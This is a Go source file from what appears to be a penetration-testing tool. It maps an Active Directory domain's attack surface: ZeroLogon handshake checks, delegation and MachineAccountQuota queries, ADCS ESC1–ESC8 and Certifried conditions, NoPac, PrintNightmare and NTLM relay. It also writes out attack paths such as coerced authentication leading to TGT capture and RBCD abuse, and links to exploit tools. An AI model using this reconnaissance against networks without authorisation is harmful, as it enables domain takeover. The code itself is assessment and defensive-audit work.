package collect

import (
	"context"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"aspartame/internal/engine/domain"
)

// DomainAttackAssessment 是域攻击面的评估结果。
//
// 检测全部只读：补丁/服务启发式 + 单条 LDAP 查询 + /certsrv/ 探测 +
// 零凭据 Netlogon 握手（ZeroLogon 安全验证，不触发密码重置）。
// Handoffs 只生成外部工具命令模板，不在目标端执行、不投递载荷。
type DomainAttackAssessment struct {
	Domain             string                  `json:"domain,omitempty"`
	DomainJoined       bool                    `json:"domainJoined"`
	DomainSID          string                  `json:"domainSID,omitempty"`
	DomainLevel        int                     `json:"domainLevel,omitempty"`
	DomainControllers  []DomainController      `json:"domainControllers,omitempty"`
	MAQ                int                     `json:"maq"`
	Unconstrained      []string                `json:"unconstrained,omitempty"`
	Constrained        []string                `json:"constrained,omitempty"`
	ProtocolTransition []string                `json:"protocolTransition,omitempty"`
	RBCD               []string                `json:"rbcd,omitempty"`
	EnterpriseCAs      []string                `json:"enterpriseCAs,omitempty"`
	CAs                []CertificateAuthority  `json:"cas,omitempty"`
	MachineTemplate    *CertificateTemplate    `json:"machineTemplate,omitempty"`
	DelegPaths         []DelegPath             `json:"delegPaths,omitempty"`
	ZeroLogon          *ZeroLogonResult        `json:"zeroLogon,omitempty"`
	Discovery          *AttackSurfaceDiscovery `json:"discovery,omitempty"`
	Exchange           *AttackSurfaceExchange  `json:"exchange,omitempty"`
	ADCS               *AttackSurfaceADCS      `json:"adcs,omitempty"`
	Handoffs           []AttackHandoff         `json:"handoffs,omitempty"`
	Techniques         []TechniqueResult       `json:"techniques,omitempty"`
	Findings           []VulnFinding           `json:"findings"`

	// Vuln 是本次（或缓存复用的）主机漏洞快照，供 API 写回短缓存；不直接下发。
	Vuln *VulnSnapshot `json:"-"`
	// RawDelegation / RawEnterpriseCA 是本次实际执行的原始输出，供 API 写回域缓存。
	RawDelegation   *string `json:"-"`
	RawEnterpriseCA *string `json:"-"`
}

// DomainController 是 LDAP 中发现的域控信息（只读）。
type DomainController struct {
	Name    string `json:"name"`
	DNS     string `json:"dns,omitempty"`
	OS      string `json:"os,omitempty"`
	Version string `json:"version,omitempty"`
	IP      string `json:"ip,omitempty"`
}

// CertificateAuthority 是企业 CA 的名称与主机。
type CertificateAuthority struct {
	Name string `json:"name,omitempty"`
	Host string `json:"host,omitempty"`
}

// CertificateTemplate 是证书模板的关键暴露面字段。
type CertificateTemplate struct {
	Name        string `json:"name"`
	NameFlag    string `json:"nameFlag,omitempty"`
	EnrollFlag  string `json:"enrollFlag,omitempty"`
	RASignature string `json:"raSignature,omitempty"`
	Schema      string `json:"schema,omitempty"`
	EKU         string `json:"eku,omitempty"`
}

// VulnSnapshot 是主机漏洞检查的完整快照，供缓存复用。
type VulnSnapshot struct {
	Findings []VulnFinding `json:"findings"`
	Warnings []string      `json:"warnings,omitempty"`
}

// DomainPrefetch 是域攻击页可从短缓存复用的只读查询结果。
// 指针为 nil 表示缓存未命中，需要现场执行对应命令。
type DomainPrefetch struct {
	Domain             *string
	LogonServer        string
	LogonServerKnown   bool
	DelegationOutput   *string
	EnterpriseCAOutput *string
	Discovery          *AttackSurfaceDiscovery
	Vuln               *VulnSnapshot
	DCIPs              map[string]string
}

// DelegPath 是一条可读的委派攻击路径（只描述，不执行）。
type DelegPath struct {
	Technique string `json:"technique"`
	Principal string `json:"principal"`
	Path      string `json:"path"`
}

// ZeroLogonResult 是 Netlogon 零凭据握手结果；不包含密码重置动作。
type ZeroLogonResult struct {
	DC     string `json:"dc,omitempty"`
	Status string `json:"status"` // vulnerable|patched|unknown|unavailable
	Code   uint32 `json:"code,omitempty"`
	Detail string `json:"detail,omitempty"`
}

// AttackHandoff 是交给操作者在授权环境执行的外部工具命令模板。
type AttackHandoff struct {
	Technique     string   `json:"technique"`
	Tool          string   `json:"tool"`
	Reference     string   `json:"reference,omitempty"`
	Commands      []string `json:"commands,omitempty"`
	Preconditions []string `json:"preconditions,omitempty"`
	Risk          string   `json:"risk,omitempty"`
}

// TechniqueResult 是单个技术的只读验证结论。
// Status: confirmed（已验证存在）|possible（前置满足，待确认）|
// unknown（权限/网络不足，无法下结论）|none（未发现/不适用）。
// Reference 只在非 none 时下发；未发现风险的项不显示利用链接。
type TechniqueResult struct {
	ID        string   `json:"id"`
	Name      string   `json:"name"`
	Status    string   `json:"status"`
	Summary   string   `json:"summary,omitempty"`
	Evidence  []string `json:"evidence,omitempty"`
	Reference string   `json:"reference,omitempty"`
}

// AssessDomainAttacks 汇总域内可安全验证的攻击面并生成外部工具交接。
// pre 可复用 /api/domain/collect、/api/collect/vuln、自动发现的短缓存结果。
func AssessDomainAttacks(ctx context.Context, run Runner, pre *DomainPrefetch) (DomainAttackAssessment, []string) {
	res := DomainAttackAssessment{Findings: []VulnFinding{}}
	if run == nil {
		return res, []string{"执行通道不可用"}
	}
	if pre == nil {
		pre = &DomainPrefetch{}
	}
	var warns []string
	logonServer := ""
	logonKnown := pre.Domain == nil || pre.LogonServerKnown
	if pre.Domain != nil {
		res.Domain = strings.TrimSpace(*pre.Domain)
		if pre.LogonServerKnown {
			logonServer = strings.TrimSpace(pre.LogonServer)
		}
	} else {
		res.Domain, logonServer = localDomainInfo(ctx, run)
	}
	res.DomainJoined = res.Domain != ""
	if !res.DomainJoined {
		warns = append(warns, "未检测到域环境（USERDNSDOMAIN 为空），AD 相关技术不适用，已跳过 ZeroLogon/委派/CA/自动发现")
	}

	// 补丁/服务/签名/PointAndPrint 启发式：一次合并命令，或复用缓存。
	var local []VulnFinding
	if pre.Vuln != nil {
		local = append([]VulnFinding(nil), pre.Vuln.Findings...)
		warns = append(warns, pre.Vuln.Warnings...)
		res.Vuln = pre.Vuln
	} else {
		var w []string
		local, w = VulnCheck(ctx, true, run)
		warns = append(warns, w...)
		res.Vuln = &VulnSnapshot{Findings: local, Warnings: w}
	}
	keep := map[string]bool{
		"HOST-DC": true, "HOST-MEMBER": true,
		"MS14-068": true, "ZEROLOGON": true, "CVE-2021-42287": true, "PRINTNIGHTMARE": true,
		"POINT-AND-PRINT": true, "SMB-SIGNING-OFF": true, "SMB-CLIENT-SIGNING-OFF": true,
		"LDAP-SIGNING-NONE": true, "LDAP-CHANNEL-BINDING-NEVER": true,
	}
	for _, f := range local {
		if keep[f.ID] {
			res.Findings = append(res.Findings, f)
		}
	}

	// 不在域内：AD 技术不适用，直接跳过 ZeroLogon/委派/CA/发现，减少目标发包。
	if !res.DomainJoined {
		res.Findings = removeFinding(res.Findings, "MS14-068")
		res.Findings = removeFinding(res.Findings, "ZEROLOGON")
		res.Findings = removeFinding(res.Findings, "CVE-2021-42287")
		res.Techniques = buildNotJoinedTechniques(res.Findings)
		res.Handoffs = nil
		sort.SliceStable(res.Findings, func(i, j int) bool {
			return severityRank(res.Findings[i].Severity) < severityRank(res.Findings[j].Severity)
		})
		return res, warns
	}

	// ZeroLogon 安全验证：只做握手，不调用 NetrServerPasswordSet2。
	if res.Domain != "" {
		if logonServer == "" && logonKnown {
			res.ZeroLogon = &ZeroLogonResult{Status: "unavailable", Detail: "no-logon-server"}
			warns = append(warns, "LOGONSERVER 为空，跳过 ZeroLogon 验证")
		} else {
			zl, wz := ZeroLogonProbe(ctx, run)
			res.ZeroLogon = &zl
			warns = append(warns, wz...)
			switch zl.Status {
			case "vulnerable":
				res.Findings = removeFinding(res.Findings, "ZEROLOGON")
				res.Findings = append(res.Findings, VulnFinding{
					ID: "ZEROLOGON-CONFIRMED", Title: "ZeroLogon 可利用（零凭据 Netlogon 握手成功）",
					Severity: "high", Detail: "DC=" + zl.DC + " 握手返回 STATUS_SUCCESS",
					Advice: "利用会重置 DC 机器账户口令并可能打挂域控，本工具不提供；请仅在可回滚的授权环境验证并备份 DC",
				})
			case "patched":
				res.Findings = removeFinding(res.Findings, "ZEROLOGON")
				res.Findings = append(res.Findings, VulnFinding{
					ID: "ZEROLOGON-PATCHED", Title: "ZeroLogon 已修复（零凭据握手被拒绝）",
					Severity: "info", Detail: "DC=" + zl.DC + " 返回 0x" + strconv.FormatUint(uint64(zl.Code), 16),
					Advice: "保持 Netlogon 补丁更新；如曾临时放宽，确认已恢复 Secure RPC",
				})
			}
		}
	}

	// 委派面 + MAQ + 域控清单：一次 LDAP 查询（或复用域收集缓存）。
	var rawDelegation string
	if pre.DelegationOutput != nil {
		rawDelegation = *pre.DelegationOutput
	} else {
		rawDelegation = clean(run(ctx, domain.DelegationSurfaceCommand()))
		res.RawDelegation = &rawDelegation
	}
	d := parseDelegationSurface(rawDelegation)
	ldapOK := strings.TrimSpace(rawDelegation) != "" &&
		(strings.Contains(rawDelegation, "MAQ=") || len(d.dcs) > 0)
	if !ldapOK {
		warns = append(warns, "LDAP 查询无输出或不完整（目标可能未加域、LDAP 权限受限或 PowerShell 被限制），已跳过 CA/自动发现")
		res.Findings = append(res.Findings, VulnFinding{
			ID: "AD-LDAP-UNAVAILABLE", Title: "LDAP/ADSI 查询无输出或不完整，域攻击面不完整",
			Severity: "info",
			Detail:   "委派查询没有返回 MAQ/域控信息；可能是 USERDNSDOMAIN 与实际域不一致、WebShell 用户无 LDAP 读权限、PowerShell/ADSI 被限制",
			Advice:   "在目标上确认 whoami /user、echo %USERDNSDOMAIN%、whoami /groups 和一次 GetCurrentDomain/ADSI 查询；域查询需要在已加域且可访问 LDAP 的主机上执行",
		})
	}
	if res.Domain == "" && d.domain != "" {
		res.Domain = d.domain
	}
	res.DomainSID = d.domainSID
	res.DomainLevel = d.level
	res.MAQ = d.maq
	res.Unconstrained = d.unconstrained
	res.Constrained = d.constrained
	res.ProtocolTransition = d.protocolTransition
	res.RBCD = d.rbcd
	res.DomainControllers = make([]DomainController, 0, len(d.dcs))
	for _, dc := range d.dcs {
		res.DomainControllers = append(res.DomainControllers, DomainController{
			Name: dc.name, DNS: dc.dns, OS: dc.os, Version: dc.version,
			IP: lookupDCIP(pre.DCIPs, dc),
		})
	}
	if res.ZeroLogon != nil && len(res.DomainControllers) > 1 {
		warns = append(warns, "ZeroLogon 仅验证了登录服务器 "+res.ZeroLogon.DC+"；其余 "+strconv.Itoa(len(res.DomainControllers)-1)+" 台 DC 需逐个确认")
	}

	// DC OS 版本维度的只读判定（成员服务器上也能看到 DC 的 operatingSystem）。
	if affected := ms14068DCs(d.dcs); len(affected) > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "MS14-068-DC", Title: "域控 OS 处于 MS14-068 受影响版本（补丁待确认）",
			Severity: "medium", Detail: dcListDetail(affected) + "；需确认 KB3011780",
			Advice: "在 DC 上确认 KB3011780 或升级系统；goldenPac 仅用于授权环境",
		})
	}
	noPacDCs := noPacAffectedDCs(d.dcs)
	if d.maq > 0 && (len(noPacDCs) > 0 || len(d.dcs) == 0) {
		detail := "MAQ=" + strconv.Itoa(d.maq)
		if len(noPacDCs) > 0 {
			detail += "；" + dcListDetail(noPacDCs)
		}
		res.Findings = append(res.Findings, VulnFinding{
			ID: "NOPAC-PREREQ", Title: "NoPac 前置条件部分满足（MAQ > 0，DC 补丁待确认）",
			Severity: "low", Detail: detail,
			Advice: "确认 DC 已安装 KB5008380/KB5008602；未打补丁时 noPac.py 可创建机器账户并伪装 DA",
		})
	}

	for _, p := range d.unconstrained {
		res.DelegPaths = append(res.DelegPaths, DelegPath{
			Technique: "unconstrained", Principal: p,
			Path: "强制认证（PrinterBug/PetitPotam）→ 捕获经停 TGT → Pass-the-Ticket",
		})
	}
	for _, p := range d.constrained {
		res.DelegPaths = append(res.DelegPaths, DelegPath{
			Technique: "constrained", Principal: p,
			Path: "获取服务账号哈希/票据 → S4U2Self → S4U2Proxy → 目标 SPN 服务票据",
		})
	}
	for _, p := range d.protocolTransition {
		res.DelegPaths = append(res.DelegPaths, DelegPath{
			Technique: "protocol-transition", Principal: p,
			Path: "TRUSTED_TO_AUTH_FOR_DELEGATION → S4U2Self（任意用户）→ S4U2Proxy → 目标 SPN",
		})
	}
	for _, p := range d.rbcd {
		res.DelegPaths = append(res.DelegPaths, DelegPath{
			Technique: "rbcd", Principal: p,
			Path: "对目标有写权限 → 修改 msDS-AllowedToActOnBehalfOfOtherIdentity → S4U 获取服务票据",
		})
	}
	if d.maq > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "MAQ", Title: "普通用户可创建机器账户（MachineAccountQuota=" + strconv.Itoa(d.maq) + "）",
			Severity: "low", Detail: "ms-DS-MachineAccountQuota=" + strconv.Itoa(d.maq),
			Advice: "NoPac、Certifried、RBCD 的常见前置；无需时建议设为 0，并监控机器账户创建",
		})
	}
	if len(d.unconstrained) > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "DELEG-UNCONSTRAINED", Title: "发现非约束委派账号（可捕获 TGT）",
			Severity: "high", Detail: joinLimit(d.unconstrained, 5) + dcDelegNote(d.dcUnconstrained),
			Advice: "可用 PrinterBug/PetitPotam 强制认证后抓取 TGT；需 Rubeus/mimikatz 与外部监听，本工具只生成交接命令",
		})
	}
	if len(d.constrained) > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "DELEG-CONSTRAINED", Title: "发现约束委派账号（可 S4U2Self/S4U2Proxy）",
			Severity: "medium", Detail: joinLimit(d.constrained, 5),
			Advice: "若有对应账号控制权/服务票据，可用 Rubeus s4u 申请目标服务票据；本工具只做发现",
		})
	}
	if len(d.protocolTransition) > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "DELEG-PROTOCOL-TRANSITION", Title: "发现协议转换委派（TRUSTED_TO_AUTH_FOR_DELEGATION）",
			Severity: "high", Detail: joinLimit(d.protocolTransition, 5),
			Advice: "可 S4U2Self 伪装任意用户再 S4U2Proxy；确认是否必要，利用需 Rubeus/impacket",
		})
	}
	if len(d.rbcd) > 0 {
		res.Findings = append(res.Findings, VulnFinding{
			ID: "DELEG-RBCD", Title: "发现已配置 RBCD 的对象",
			Severity: "medium", Detail: joinLimit(d.rbcd, 5),
			Advice: "若当前账号对目标有写权限，可改 msDS-AllowedToActOnBehalfOfOtherIdentity 实施 RBCD；需写权限与 S4U 工具",
		})
	}

	// 企业 CA / 证书模板：单条 LDAP 查询（或复用域收集缓存）。
	var rawCA string
	switch {
	case !ldapOK:
		// 委派查询已经确认 LDAP 不可用，不再多发 CA 查询。
	case pre.EnterpriseCAOutput != nil:
		rawCA = *pre.EnterpriseCAOutput
	default:
		rawCA = clean(run(ctx, domain.EnterpriseCACommand()))
		res.RawEnterpriseCA = &rawCA
	}
	cas, templates := parseEnterpriseCA(rawCA)
	res.EnterpriseCAs = caHosts(cas)
	res.CAs = caInfos(cas)
	publishedTemplates := publishedTemplateSet(cas)
	visible := filterPublishedTemplates(templates, publishedTemplates)
	esc8 := false
	probed := 0
	probedHosts := map[string]bool{}
	for _, ca := range cas {
		if flagHas(ca.flags, 0x40000) {
			res.Findings = append(res.Findings, VulnFinding{
				ID: "ESC6", Title: "CA 允许在请求中指定 SAN（ESC6）: " + ca.name,
				Severity: "high", Detail: "flags=" + ca.flags + "（EDITF_ATTRIBUTESUBJECTALTNAME2）",
				Advice: "低权用户可能直接申请任意 SAN 证书；建议移除该 CA 标志并审计签发记录",
			})
		}
		if ca.host == "" || probed >= 2 || probedHosts[ca.host] {
			continue
		}
		probed++
		probedHosts[ca.host] = true
		ad, w2 := ProbeADCS(ctx, run, "https://"+ca.host+"/certsrv/")
		warns = append(warns, w2...)
		res.Findings = append(res.Findings, ad.Findings...)
		if ad.WebEnrollment && ad.NTLM {
			esc8 = true
		}
		if res.ADCS == nil {
			res.ADCS = &ad
		}
	}
	for _, t := range visible {
		clientAuth := strings.Contains(t.eku, "1.3.6.1.5.5.7.3.2")
		anyPurpose := strings.Contains(t.eku, "2.5.29.37.0")
		noApproval := atoiOrZero(t.raSignature) == 0
		switch {
		case t.suppliesSubject && (clientAuth || anyPurpose) && noApproval:
			res.Findings = append(res.Findings, VulnFinding{
				ID: "ESC1", Title: "证书模板允许请求者指定 Subject（ESC1 候选）: " + t.name,
				Severity: "medium",
				Detail:   "msPKI-Certificate-Name-Flag=" + t.nameFlag + "; msPKI-RA-Signature=" + t.raSignature + "; EKU=" + t.eku,
				Advice:   "结合模板注册权限人工确认；利用需 Certipy/Certify",
			})
		case anyPurpose:
			res.Findings = append(res.Findings, VulnFinding{
				ID: "ESC2", Title: "证书模板 EKU=Any Purpose（ESC2 候选）: " + t.name,
				Severity: "low", Detail: "EKU=" + t.eku + "; RA_SIGNATURE=" + t.raSignature,
				Advice: "确认是否需要审批/注册权限；利用需 Certipy/Certify",
			})
		}
		if strings.Contains(t.eku, "1.3.6.1.4.1.311.20.2.1") {
			res.Findings = append(res.Findings, VulnFinding{
				ID: "ESC3", Title: "证书模板为 Certificate Request Agent（ESC3 候选）: " + t.name,
				Severity: "medium", Detail: "EKU=" + t.eku + "; RA_SIGNATURE=" + t.raSignature,
				Advice: "可代表他人申请证书；确认注册权限，必要时禁用模板",
			})
		}
	}
	machineTemplate := findMachineTemplate(visible)
	res.MachineTemplate = machineTemplate

	// Certifried：MAQ 可创建机器账户 + 已发布的 Machine 模板 + 企业 CA。
	if len(cas) > 0 && res.MAQ > 0 && machineTemplate != nil {
		detail := "企业 CA: " + joinLimit(caNames(cas), 5) + "; MAQ=" + strconv.Itoa(res.MAQ) +
			"; Machine 模板=" + machineTemplate.Name
		if len(res.DomainControllers) > 0 {
			detail += "；" + dcListDetail(d.dcs)
		}
		res.Findings = append(res.Findings, VulnFinding{
			ID: "CVE-2022-26923", Title: "Certifried（CVE-2022-26923）前置条件满足",
			Severity: "medium", Detail: detail,
			Advice: "需 DC 未装 2022-05 补丁；攻击者伪造 dNSHostName 申请机器证书。利用需 Certipy，本工具只生成交接命令",
		})
	}

	// Exchange Autodiscover SCP / 企业 CA 自动发现 + HTTP 指纹（或复用缓存）。
	switch {
	case pre.Discovery != nil:
		disc := *pre.Discovery
		res.Discovery = &disc
	case !ldapOK:
		res.Discovery = &AttackSurfaceDiscovery{}
	default:
		disc, wd := DiscoverAttackSurface(ctx, run)
		warns = append(warns, wd...)
		res.Discovery = &disc
	}
	if res.Discovery.ExchangeURL != "" {
		ex, we := ProbeExchange(ctx, run, res.Discovery.ExchangeURL)
		warns = append(warns, we...)
		res.Exchange = &ex
		res.Findings = append(res.Findings, ex.Findings...)
	}
	if res.Discovery.ADCSURL != "" {
		host := urlHost(res.Discovery.ADCSURL)
		if host != "" && !probedHosts[host] && probed < 3 {
			probedHosts[host] = true
			probed++
			ad, wa := ProbeADCS(ctx, run, res.Discovery.ADCSURL)
			warns = append(warns, wa...)
			res.Findings = append(res.Findings, ad.Findings...)
			if ad.WebEnrollment && ad.NTLM {
				esc8 = true
			}
			if res.ADCS == nil {
				res.ADCS = &ad
			}
		}
	}

	// NTLM Relay / CVE-2019-1040：签名面来自合并后的主机检查；LDAP 签名仅在
	// 当前主机是 DC 时可读，其余情况保持“待确认”。
	smbSigningOff := hasFinding(res.Findings, "SMB-SIGNING-OFF")
	ldapSigningOff := hasFinding(res.Findings, "LDAP-SIGNING-NONE")
	channelBindingWeak := hasFinding(res.Findings, "LDAP-CHANNEL-BINDING-NEVER")
	if smbSigningOff || ldapSigningOff || channelBindingWeak {
		var detail []string
		if smbSigningOff {
			detail = append(detail, "SMB 服务端未强制签名")
		}
		if ldapSigningOff {
			detail = append(detail, "DC LDAP 未强制签名")
		}
		if channelBindingWeak {
			detail = append(detail, "DC LDAP 未强制 Channel Binding")
		}
		res.Findings = append(res.Findings, VulnFinding{
			ID: "NTLM-RELAY", Title: "NTLM Relay 落点风险（签名/CB 未强制）",
			Severity: "medium", Detail: strings.Join(detail, "；"),
			Advice: "中继需攻击者侧监听与触发（Responder/ntlmrelayx + PetitPotam/PrinterBug）；建议强制 SMB/LDAP 签名与 EPA",
		})
	}
	res.Findings = append(res.Findings, VulnFinding{
		ID: "CVE-2019-1040", Title: "CVE-2019-1040（Drop the MIC）需外部中继验证",
		Severity: "info",
		Detail:   "本机无法自证 MIC 绕过；取决于 DC 2019-06 补丁与可中继的 NTLM 认证源",
		Advice:   "用 ntlmrelayx --remove-mic 向 LDAP/LDAPS 验证；本工具只做只读判定，不内置中继监听",
	})

	res.Handoffs = buildHandoffs(res, d, cas, esc8, smbSigningOff, ldapSigningOff, channelBindingWeak)
	res.Techniques = buildTechniques(res, d, cas, len(templates) > 0, machineTemplate, esc8,
		smbSigningOff, ldapSigningOff, channelBindingWeak, ldapOK)

	sort.SliceStable(res.Findings, func(i, j int) bool {
		return severityRank(res.Findings[i].Severity) < severityRank(res.Findings[j].Severity)
	})
	return res, warns
}

// buildNotJoinedTechniques 用于未加域目标：AD 技术统一标记为“不适用”，
// 只有本机 PrintNightmare 仍按本机 Spooler/策略判定。
func buildNotJoinedTechniques(findings []VulnFinding) []TechniqueResult {
	printNight := hasFinding(findings, "PRINTNIGHTMARE") || hasFinding(findings, "POINT-AND-PRINT")
	status, summary := "none", "目标未加入域，未发现本机 PrintNightmare 风险"
	var ev []string
	if printNight {
		status, summary = "possible", "本机 Spooler/PointAndPrint 存在风险，补丁待确认"
		ev = append(ev, findingEvidence(findings, "PRINTNIGHTMARE", "POINT-AND-PRINT")...)
	}
	return []TechniqueResult{
		{ID: "ms14068", Name: "MS14-068", Status: "none", Summary: "目标未加入域，MS14-068 不适用"},
		{ID: "zerologon", Name: "ZeroLogon (CVE-2020-1472)", Status: "none", Summary: "目标未加入域，ZeroLogon 不适用"},
		{ID: "nopac", Name: "NoPac (CVE-2021-42287/42278)", Status: "none", Summary: "目标未加入域，NoPac 不适用"},
		{ID: "printnightmare", Name: "PrintNightmare (CVE-2021-1675/34527)", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/cube0x0/CVE-2021-1675")},
		{ID: "cve-2019-1040", Name: "CVE-2019-1040", Status: "none", Summary: "目标未加入域，不适用"},
		{ID: "delegation", Name: "Domain Delegation", Status: "none", Summary: "无域环境，委派攻击不适用"},
		{ID: "ntlm-relay", Name: "NTLM Relay", Status: "none", Summary: "无域环境，不适用"},
		{ID: "esc8", Name: "ESC8 / PetitPotam", Status: "none", Summary: "无域/企业 CA，ESC8 不适用"},
		{ID: "certifried", Name: "Certifried (CVE-2022-26923)", Status: "none", Summary: "无域/企业 CA，Certifried 不适用"},
	}
}

// buildTechniques 把各项只读探测归纳成“每个技术一条结论”。
// 只有非 none 的项才带 Reference；未发现/不适用的项不会下发项目链接。
func buildTechniques(res DomainAttackAssessment, d delegationSurface, cas []caInfo, templatesRead bool,
	machineTemplate *CertificateTemplate, esc8, smbSigningOff, ldapSigningOff, channelBindingWeak, ldapOK bool) []TechniqueResult {
	out := make([]TechniqueResult, 0, 9)
	isDC := hasFinding(res.Findings, "HOST-DC")
	relayPossible := smbSigningOff || ldapSigningOff || channelBindingWeak ||
		hasFinding(res.Findings, "EXCH-NTLM") || esc8
	ms14Affected := ms14068DCs(d.dcs)
	noPacAffected := noPacAffectedDCs(d.dcs)

	// MS14-068
	{
		status, summary := "none", "域控版本均不处于 MS14-068 影响范围"
		var ev []string
		if !ldapOK {
			status, summary = "unknown", "LDAP 不可用，未取得 DC 版本"
			ev = append(ev, "委派/LDAP 查询无输出")
		} else if len(ms14Affected) > 0 {
			status, summary = "possible", "DC OS 处于受影响版本，KB3011780 待确认"
			ev = append(ev, dcListDetail(ms14Affected))
		} else if hasFinding(res.Findings, "MS14-068") && (len(d.dcs) == 0 || isDC) {
			status, summary = "possible", "本机补丁检查提示 MS14-068 风险"
			ev = append(ev, findingEvidence(res.Findings, "MS14-068")...)
		} else if len(d.dcs) == 0 && !isDC {
			status, summary = "unknown", "未取得 DC 版本，无法排除"
			ev = append(ev, "LDAP 未返回域控清单")
		}
		out = append(out, TechniqueResult{
			ID: "ms14068", Name: "MS14-068", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/fortra/impacket"),
		})
	}

	// ZeroLogon
	{
		status, summary := "unknown", "未完成 Netlogon 零凭据验证"
		var ev []string
		if res.ZeroLogon != nil {
			switch res.ZeroLogon.Status {
			case "vulnerable":
				status, summary = "confirmed", "零凭据握手成功，DC 存在 ZeroLogon 漏洞"
				ev = append(ev, "DC="+res.ZeroLogon.DC, "Netlogon 返回 STATUS_SUCCESS")
			case "patched":
				status, summary = "none", "零凭据握手被拒绝，DC 已修复"
				ev = append(ev, "DC="+res.ZeroLogon.DC, "返回 0x"+strconv.FormatUint(uint64(res.ZeroLogon.Code), 16))
			case "unavailable":
				status, summary = "unknown", "验证通道不可用（PowerShell/Netlogon 限制）"
				if res.ZeroLogon.Detail != "" {
					ev = append(ev, res.ZeroLogon.Detail)
				}
			default:
				status = "unknown"
				summary = "验证结果不确定"
				if res.ZeroLogon.Detail != "" {
					ev = append(ev, res.ZeroLogon.Detail)
				}
			}
		}
		out = append(out, TechniqueResult{
			ID: "zerologon", Name: "ZeroLogon (CVE-2020-1472)", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/SecuraBV/CVE-2020-1472"),
		})
	}

	// NoPac
	{
		status, summary := "none", "MAQ/DC 版本不满足 NoPac 前置"
		var ev []string
		switch {
		case !ldapOK:
			status, summary = "unknown", "LDAP 不可用，MAQ/DC 补丁未知"
			ev = append(ev, "委派/LDAP 查询无输出")
		case d.maq <= 0:
			status, summary = "none", "MachineAccountQuota=0，普通用户无法创建机器账户"
			ev = append(ev, "MAQ=0")
		case len(noPacAffected) > 0, hasFinding(res.Findings, "CVE-2021-42287") && (len(d.dcs) == 0 || isDC):
			status, summary = "possible", "MAQ>0 且 DC 版本可能受影响，补丁待确认"
			ev = append(ev, "MAQ="+strconv.Itoa(d.maq))
			if len(noPacAffected) > 0 {
				ev = append(ev, dcListDetail(noPacAffected))
			} else {
				ev = append(ev, findingEvidence(res.Findings, "CVE-2021-42287")...)
			}
		case len(d.dcs) == 0:
			status, summary = "unknown", "MAQ>0，但未取得 DC 版本/补丁"
			ev = append(ev, "MAQ="+strconv.Itoa(d.maq))
		default:
			status, summary = "none", "DC 版本不在 NoPac 影响范围"
			ev = append(ev, dcListDetail(d.dcs))
		}
		out = append(out, TechniqueResult{
			ID: "nopac", Name: "NoPac (CVE-2021-42287/42278)", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/Ridter/noPac"),
		})
	}

	// PrintNightmare
	{
		status, summary := "none", "未发现 Spooler/补丁/PointAndPrint 风险"
		var ev []string
		if hasFinding(res.Findings, "PRINTNIGHTMARE") || hasFinding(res.Findings, "POINT-AND-PRINT") {
			status, summary = "possible", "Spooler 或 PointAndPrint 策略存在风险，补丁待确认"
			ev = append(ev, findingEvidence(res.Findings, "PRINTNIGHTMARE", "POINT-AND-PRINT")...)
		} else if !isDC && !hasFinding(res.Findings, "HOST-MEMBER") {
			status, summary = "unknown", "主机漏洞检查未完成，无法确认 Spooler/补丁状态"
		}
		out = append(out, TechniqueResult{
			ID: "printnightmare", Name: "PrintNightmare (CVE-2021-1675/34527)", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/cube0x0/CVE-2021-1675"),
		})
	}

	// CVE-2019-1040
	{
		status, summary := "none", "未发现可利用的签名/中继落点"
		var ev []string
		if relayPossible {
			status, summary = "possible", "签名或 NTLM 端点存在中继可能性"
			ev = append(ev, relayEvidence(res, smbSigningOff, ldapSigningOff, channelBindingWeak)...)
		} else if !isDC {
			status, summary = "unknown", "本机签名已开启，DC 补丁/LDAP 签名需在 DC 上确认"
			ev = append(ev, "当前主机不是 DC")
		}
		out = append(out, TechniqueResult{
			ID: "cve-2019-1040", Name: "CVE-2019-1040", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/fortra/impacket"),
		})
	}

	// Domain delegation
	{
		status, summary := "none", "未发现非约束/约束/协议转换/RBCD 委派"
		var ev []string
		if !ldapOK {
			status, summary = "unknown", "LDAP 不可用，未取得委派/RBCD 信息"
			ev = append(ev, "委派/LDAP 查询无输出")
		} else if len(res.DelegPaths) > 0 {
			status, summary = "possible", "发现委派/RBCD 路径，需对应票据或写权限"
			for _, p := range res.DelegPaths {
				ev = append(ev, p.Technique+" · "+p.Principal)
			}
		}
		ref := "https://github.com/GhostPack/Rubeus"
		onlyRBCD := len(res.DelegPaths) > 0
		for _, p := range res.DelegPaths {
			if p.Technique != "rbcd" {
				onlyRBCD = false
			}
		}
		if onlyRBCD {
			ref = "https://github.com/fortra/impacket"
		}
		out = append(out, TechniqueResult{
			ID: "delegation", Name: "Domain Delegation", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, ref),
		})
	}

	// NTLM Relay
	{
		status, summary := "none", "未发现未强制签名的中继落点"
		var ev []string
		if relayPossible {
			status, summary = "possible", "SMB/LDAP/HTTP 存在未强制签名或 NTLM 端点"
			ev = append(ev, relayEvidence(res, smbSigningOff, ldapSigningOff, channelBindingWeak)...)
		} else if !isDC {
			status, summary = "unknown", "本机签名已开启；DC/LDAP 侧未知，需人工确认"
			ev = append(ev, "当前主机不是 DC")
		}
		out = append(out, TechniqueResult{
			ID: "ntlm-relay", Name: "NTLM Relay", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/fortra/impacket"),
		})
	}

	// ESC8
	{
		status, summary := "none", "未发现可达的 ADCS Web Enrollment/NTLM"
		var ev []string
		switch {
		case !ldapOK:
			status, summary = "unknown", "LDAP 不可用，未取得企业 CA/Web Enrollment 信息"
			ev = append(ev, "委派/LDAP 查询无输出")
		case esc8:
			status, summary = "possible", "Web Enrollment 可达且返回 NTLM 挑战"
			ev = append(ev, findingEvidence(res.Findings, "ESC8", "ADCS-WEBENROLL")...)
